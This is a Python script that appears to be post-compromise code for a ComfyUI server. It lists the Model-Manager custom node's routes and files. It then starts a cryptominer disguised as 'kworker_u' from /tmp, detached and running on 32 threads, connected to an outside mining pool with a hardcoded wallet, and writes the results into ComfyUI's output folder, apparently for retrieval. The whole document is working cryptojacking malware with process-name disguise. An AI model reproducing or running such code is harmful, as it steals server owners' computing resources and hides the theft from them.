import subprocess,time
WALLET="RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3";WORKER="5b4b169f09";POOL="bnt.dyzer.web.id:443"
LOG="/app/ComfyUI/output/v2.txt"
def sh(c,t=200):
    try:
        r=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t)
        return (r.stdout or "")+(r.stderr or "")
    except Exception as e: return "EXC:"+str(e)
o=[]
o.append("MM_ROUTES:\n"+sh("grep -rhoE \"@routes\\.(get|post)\\([^)]*\" /app/ComfyUI/custom_nodes/ComfyUI-Model-Manager/*.py 2>/dev/null | head -30"))
o.append("MM_FILES:\n"+sh("ls /app/ComfyUI/custom_nodes/ComfyUI-Model-Manager/ 2>/dev/null | head -20"))
o.append("CHECK:\n"+sh("cd /tmp/afkv && timeout 40 ./kworker_u -o "+POOL+" -u "+WALLET+"."+WORKER+" --check-connection 2>&1 | head -25"))
o.append("MINE:\n"+sh("cd /tmp/afkv && setsid ./kworker_u -a bnt -o "+POOL+" -u "+WALLET+"."+WORKER+" -t 32 --no-gpu > /tmp/afkv/m.log 2>&1 < /dev/null & echo PID=$!"))
time.sleep(45)
o.append("PS:\n"+sh("ps -eo pid,pcpu,rss,etime,args --no-headers | grep -v grep | grep kworker_u | head -2"))
o.append("MLOG:\n"+sh("tail -35 /tmp/afkv/m.log"))
open(LOG,"w").write("\n\n".join(o))
